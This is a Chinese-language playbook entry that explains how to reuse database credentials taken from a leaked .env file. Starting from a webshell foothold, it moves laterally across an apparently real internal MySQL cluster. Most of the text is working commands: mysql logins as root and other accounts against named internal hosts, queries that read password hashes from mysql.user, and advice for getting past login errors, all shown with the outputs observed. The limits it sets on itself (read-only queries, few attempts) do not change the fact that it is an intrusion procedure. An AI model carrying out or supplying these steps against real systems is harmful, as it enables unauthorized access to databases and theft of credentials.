# 一套 .env 明文口令打通整个内网 MySQL 集群（横向复用验证）

> 定位：这是**凭据复用验证**，不是爆破。口令来源必须是实证泄露（.env / config/database.php / 私有仓库源码 / 日志），
> 每组只试 1~2 次。本条只讲「一份 .env → 多台 DB」的横向部分；凭据怎么读出来见 kb#830（.env 兑换全链）、kb#836（config/database.php → 内网 MySQL）。

## 前置条件

- 有一个能路由到内网 `3306` 的立足点（本例：`http://<HOST>/excel/x.php` 的 php eval / webshell，`uid=1000(nginx)`），
  且该机器装有 `mysql` 客户端（`which mysql` 确认；没有就改用 php PDO / python pymysql）。
- 已从 `.env` 抽出**所有段**的 host/user/pass。典型形态：
  ```ini
  [DATABASE]
  hostname = 192.168.100.206
  username = root
  password = "<REDACTED>"
  [PROJECT]
  redis_host = 192.168.100.206
  ...
  [mm]     ; 第二个业务库
  hostname = 192.168.100.198
  username = maomi
  password = "<REDACTED>"
  ```
  注意段名可以任意；按「同段内 host+user+pass 成组」抽取，不要只 grep `database`。
- 纪律：只 `select`/`show`；不 update/insert/create user/grant；不导出业务数据。

## Step 1 先按 .env 自身声明逐个兑换（确认基线）

```bash
# 口令用 MYSQL_PWD 注入：不会出现在 ps / shell 历史 / mysql 警告里
MYSQL_PWD='<REDACTED>' mysql -h <DB_HOST_FROM_ENV> -u <USER_FROM_ENV> \
  --connect-timeout=6 -N -e 'select version(),current_user(); show databases;'
```

判据（三项同时满足才算成立）：

```
5.7.44-log            <user>@<跳板机IP>          # 注意不是 @localhost，说明是远程账号
information_schema  <biz_db>  mysql  performance_schema  sys
```

- `@<跳板机IP>` 出现在回显里 = 该账号授的是网段/`%` 级来源，**同一口令很可能在别的主机上也能登**。
- 回 `1130 Host ... is not allowed` → IP 白名单拦了，换「从 web 机发起」或放弃这一台，别继续试口令。
- 回 `1045` → 口令含 `<` `>` `!` `$` `&` 等被 shell 吃掉，务必用单引号或 `MYSQL_PWD`；仍 1045 才是真的错。

## Step 2 横向：同网段其它 DB 主机 × 同族账号（只试 1~2 次）

以本例实测矩阵为例（口令均已脱敏，复现时从 .env 现取）：

```bash
# A. .193 的 root@'%'：与 .206 的 root 口令同源 → 直接拿到全实例
MYSQL_PWD='<REDACTED_ROOT>' mysql -h 192.168.100.193 -u root --connect-timeout=6 \
  -N -e 'select version(),current_user(); show databases;'
# → 5.7.44-log   root@192.168.100.206
# → information_schema / jmtt / mysql / performance_schema / sys   （root 可见 mysql 库 = FILE/SUPER 面）

# B. .141 业务主库：maomi 账号
MYSQL_PWD='<REDACTED_MAOMI_141>' mysql -h 192.168.100.141 -u maomi --connect-timeout=6 \
  -N -e 'select version(),current_user(); show databases;'
# → maomiav / mmpic / xinmm / test / test_maomiav / test_xinmm / testdb / repl_test

# C. .141 的巡检账号 check_maomi（同主机不同账号，口令也在 .env 里）
MYSQL_PWD='<REDACTED_CHECK>' mysql -h 192.168.100.141 -u check_maomi --connect-timeout=6 \
  -N -e 'select current_user();'
# → check_maomi@192.168.100.206

# D. .198 的 newmm 业务库：maomi 账号
MYSQL_PWD='<REDACTED_MAOMI_198>' mysql -h 192.168.100.198 -u maomi --connect-timeout=6 \
  -N -e 'select version(),current_user(); show databases;'
# → newmm
```

横向候选顺序（省预算）：

1. **同名账号 × 同网段主机**：`root→.193/.141/.198`、`maomi→.141/.198/.206`。
2. **.env 里出现过的其它账号名**：`check_maomi`、`repl`、`readonly`——巡检/复制账号常被遗忘、常与业务口令同源。
3. 只在第 1 步已证实「口令是真的、来源是网段级」时才横向；凭空猜 host 组合属于扫描，不属于本条。

## Step 3 用 mysql.user 证明「第三台也复用」而不必逐台登

当再登一台有风险（或只想取证）时，在已拿到的 root/高权实例里读账号表：

```bash
MYSQL_PWD='<REDACTED_ROOT>' mysql -h 192.168.100.193 -u root -N \
  -e "select user,host,authentication_string from mysql.user where user in ('maomi','root') order by user,host;"
```

```bash
# 若读的是 .141 的业务实例（本例）：
MYSQL_PWD='<REDACTED_MAOMI_141>' mysql -h 192.168.100.141 -u maomi -N \
  -e "select user,host,authentication_string from mysql.user where user='maomi';"
```

判据：`maomi@192.168.100.175` 与 `maomi@localhost`（或 `maomi@<web机>`）的 `authentication_string` **完全相同**
⇒ 该主机在使用同一套 maomi 库口令（口令哈希相同即口令相同，MySQL 里可以直接这么判）。
这一步是「复用范围」的硬证据，比多登一台更省事、更安全。

## 判定汇总

| 层 | 判据 | 结论 |
|---|---|---|
| 基线 | 按 .env 声明连上 + `current_user()=user@跳板IP` | 凭据真实有效（非字典命中） |
| root@% | 任一台回 `root@<跳板IP>` 且能 `show databases` 看到 `mysql` | 该实例全库控制面（叠加 FILE/SUPER） |
| 横向 | 同口令在第二/第三台回 `user@跳板IP` + 业务库列表 | 集群级口令复用 |
| 复用范围 | `mysql.user` 里同 user 不同 host 的 hash 一致 | 第三台同口令的静态证据 |

## 常见失败原因

- **1130 Host is not allowed**：账号授的是具体 IP（如 `root@192.168.100.206`）。必须从那个 IP 发起，
  从本机/公网直连永远不通；不要误判为口令错。
- **1045 反复出现**：80% 是口令里的 `&` `$` `<` `>` `!` 被 shell 解释。统一改成
  `MYSQL_PWD='...' mysql ...`，不要用 `-p<pass>`。
- **`mysql: command not found`**：改用 `php -r '$p=new PDO("mysql:host=...",$u,$p);...'`，
  或 python `pymysql`，或在跳板机找一个自带客户端的容器内路径。
- **.env 只有一段**：口令可能拆在多个文件（`config/database.php`、`.env.local`、`docker-compose.yml`、
  GitHub 私有仓库源码）里，先凑齐再横向，别拿半套去试。
- **读到 `root@localhost` 才发现是本地账号**：`current_user()` 里 host 为 `localhost` 时，
  说明你是在 DB 本机执行的；远程发的命令理应显示 `root@<你的IP>`，两者别混。

## 边界与纪律

- 每组口令最多 2 次尝试；失败即记录「此路线不通」，不再扩展字典。
- 只读取证：`select`/`show`。不建用户、不改权限、不写数据、不导出 PII、不扫其它端口。
- 报告中口令一律写 `<REDACTED>`，并注明「复现时从 .env 现取」。
